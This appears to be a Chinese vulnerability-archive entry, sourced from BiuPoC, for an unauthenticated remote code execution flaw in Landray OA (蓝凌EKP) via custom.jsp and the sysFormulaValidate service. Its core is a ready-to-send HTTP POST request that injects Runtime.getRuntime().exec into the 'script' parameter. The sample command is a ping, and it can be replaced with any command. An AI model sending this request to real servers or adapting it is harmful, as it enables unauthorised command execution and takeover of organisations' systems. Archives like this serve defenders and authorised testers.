---
title: 蓝凌OA /dataxml.jsp 路径 sysFormulaValidate 存在远程代码执行漏洞
cve: ''
severity: 严重
type: 远程代码执行
vendor: landray
product: 蓝凌EKP
published: '2023-01-06'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0ffc476c-dd4e-4cbb-bb17-eb46c9c5bb68
biupoc_url: https://poc.biu.life/ti/KywcU50YyXi5np_WJvIrOGa_GJ7iRmH8vXI1Lpj9mtK14R3gTs6bwJdluG1x21-naIVKGjt_PezjfaWdgOKZ1sZEoZ15qVaefjH0T2dB0T7BC9VbEo2Bh2WedKfQhMALQpA4lGIZOd_H
references:
- https://stack.chaitin.com/vuldb/detail/0ffc476c-dd4e-4cbb-bb17-eb46c9c5bb68
---

# 蓝凌OA /dataxml.jsp 路径 sysFormulaValidate 存在远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KywcU50YyXi5np_WJvIrOGa_GJ7iRmH8vXI1Lpj9mtK14R3gTs6bwJdluG1x21-naIVKGjt_PezjfaWdgOKZ1sZEoZ15qVaefjH0T2dB0T7BC9VbEo2Bh2WedKfQhMALQpA4lGIZOd_H) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程代码执行
- **影响产品**：蓝凌EKP
- **收录日期**：2023-01-06
- **PoC 状态**：Public

## 描述

蓝凌OA dataxml.jsp文件 存在命令执行漏洞，可以通过 custom.jsp 文件未授权执行命令，或者通过其他未授权漏洞组合进行未授权执行命令

## PoC

```http
POST /sys/ui/extend/varkind/custom.jsp HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 141
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

var={"body":{"file":"/tic/core/resource/js/erp_data.jsp"}}&erpServcieName=sysFormulaValidate&script=Runtime.getRuntime().exec("ping -nc 1 ");
```

独立文件：[`pocs/2023/2023_蓝凌oa-dataxml-jsp-路径-sysformulavalidate-存在远程代码执行漏洞.http`](../../pocs/2023/2023_蓝凌oa-dataxml-jsp-路径-sysformulavalidate-存在远程代码执行漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/0ffc476c-dd4e-4cbb-bb17-eb46c9c5bb68
